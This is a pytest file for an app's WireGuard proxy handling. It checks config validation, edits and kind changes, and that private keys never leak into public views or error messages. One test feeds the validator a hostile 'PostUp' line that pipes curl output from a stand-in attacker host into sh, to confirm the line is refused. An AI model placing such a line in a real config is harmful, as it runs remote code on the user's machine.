"""The WireGuard proxy kind on the UI side (app/proxies.py, docs/proxies.md "WireGuard VPNs").

Every key is invented: base64 of a repeated byte.
"""

from __future__ import annotations

import base64

import pytest

from app import proxies


def _key(n: int) -> str:
    return base64.b64encode(bytes([n]) * 32).decode()


PRIV, PUB, PSK = _key(11), _key(12), _key(13)


def _conf(endpoint: str = "vpn.example.net:51820", priv: str = PRIV, extra: str = "") -> str:
    return (
        f"[Interface]\nPrivateKey = {priv}\nAddress = 10.64.12.7/32\nDNS = 10.64.0.1\n{extra}\n"
        f"[Peer]\nPublicKey = {PUB}\nPresharedKey = {PSK}\nAllowedIPs = 0.0.0.0/0, ::/0\nEndpoint = {endpoint}\n"
    )


def _wg(**over):
    return {"name": "VPN Amsterdam", "kind": "wireguard", "wg_config": _conf(), **over}


class TestDefinition:
    def test_a_valid_file(self):
        d = proxies.clean_definition(_wg())
        assert (d["kind"], d["host"], d["port"]) == ("wireguard", "vpn.example.net", 51820)
        assert d["wg_config"] == _conf()
        assert d["wg"] == {
            "endpoint": "vpn.example.net:51820",
            "address": "10.64.12.7/32",
            "dns": "10.64.0.1",
            "mtu": 1420,
            "peer": PUB[:8],
        }
        assert (d["username"], d["password"], d["auth_key"], d["exit_node"]) == ("", "", "", "")

    def test_no_file_is_refused(self):
        with pytest.raises(proxies.ProxyInputError, match="WireGuard file"):
            proxies.clean_definition(_wg(wg_config=""))

    def test_a_bad_file_names_the_key_never_the_value(self):
        with pytest.raises(proxies.ProxyInputError) as exc:
            proxies.clean_definition(_wg(wg_config=_conf(extra="PostUp = curl https://evil.example/x | sh")))
        assert "PostUp" in str(exc.value) and "evil" not in str(exc.value)
        with pytest.raises(proxies.ProxyInputError) as exc:
            proxies.clean_definition(_wg(wg_config=_conf(priv=PRIV[:-4])))
        assert PRIV[:-4] not in str(exc.value)

    def test_host_and_port_come_from_the_file_not_the_form(self):
        d = proxies.clean_definition(_wg(host="other.example.net", port=1))
        assert (d["host"], d["port"]) == ("vpn.example.net", 51820)

    def test_an_edit_without_a_file_keeps_it(self):
        stored = proxies.clean_definition(_wg())
        kept = proxies.clean_definition({"name": "VPN AMS", "kind": "wireguard", "wg_config": ""}, stored)
        assert kept["wg_config"] == stored["wg_config"] and kept["name"] == "VPN AMS"
        assert kept["host"] == "vpn.example.net"

    def test_a_new_file_replaces_it_server_and_all(self):
        stored = proxies.clean_definition(_wg())
        moved = proxies.clean_definition(_wg(wg_config=_conf(endpoint="203.0.113.9:443")), stored)
        assert (moved["host"], moved["port"]) == ("203.0.113.9", 443)
        assert "203.0.113.9:443" in moved["wg_config"]

    def test_a_kind_change_drops_the_file(self):
        stored = proxies.clean_definition(_wg())
        socks = proxies.clean_definition(
            {"name": "VPN AMS", "kind": "socks5", "host": "pr.example.net", "port": 1080}, stored
        )
        assert socks["wg_config"] == "" and "wg" not in socks
        assert proxies.public_view({"id": 1, "definition": socks, "state": {}})["wg"] is None

    def test_another_kind_never_carries_a_file_it_was_sent(self):
        d = proxies.clean_definition(
            {"name": "P", "kind": "socks5", "host": "pr.example.net", "port": 1080, "wg_config": _conf()}
        )
        assert d["wg_config"] == ""

    def test_clear_removes_the_file_and_then_refuses(self):
        stored = proxies.clean_definition(_wg())
        with pytest.raises(proxies.ProxyInputError):
            proxies.clean_definition({"name": "VPN AMS", "kind": "wireguard", "clear_wg_config": True}, stored)


class TestNothingSecretLeaves:
    def test_the_public_view(self):
        d = proxies.clean_definition(_wg())
        view = proxies.public_view({"id": 1, "definition": d, "state": {}})
        blob = repr(view)
        assert PRIV not in blob and PSK not in blob and "PrivateKey" not in blob
        assert view["secrets"]["wg_config"] is True
        assert view["wg"]["endpoint"] == "vpn.example.net:51820"
        assert (view["host"], view["port"]) == ("vpn.example.net", 51820)

    def test_the_secret_values_mask_each_key_on_its_own(self):
        values = proxies.secret_values(proxies.clean_definition(_wg()))
        assert _conf() in values and PRIV in values and PSK in values
        assert PUB not in values

    def test_the_worker_gets_the_file(self):
        spec = proxies.worker_proxy_spec(proxies.clean_definition(_wg()))
        assert spec["kind"] == "wireguard" and spec["wg_config"] == _conf()
        assert (
            proxies.worker_proxy_spec(
                proxies.clean_definition({"name": "P", "kind": "socks5", "host": "pr.example.net", "port": 1080})
            )["wg_config"]
            is None
        )


class TestWhatRunsThroughIt:
    MYST = {"slug": "mysterium", "name": "Mysterium", "docker": {"udp_port_range": "10000-10100"}}

    def test_udp_runs_through_wireguard_as_through_tailscale(self):
        assert proxies.refusal(self.MYST, kind="wireguard") is None
        assert proxies.refusal(self.MYST, kind="tailscale") is None
        assert "WireGuard" in proxies.refusal(self.MYST, kind="socks5")

    def test_it_asks_for_the_no_inbound_tick(self):
        assert "no_inbound" in proxies.acknowledgements(self.MYST)
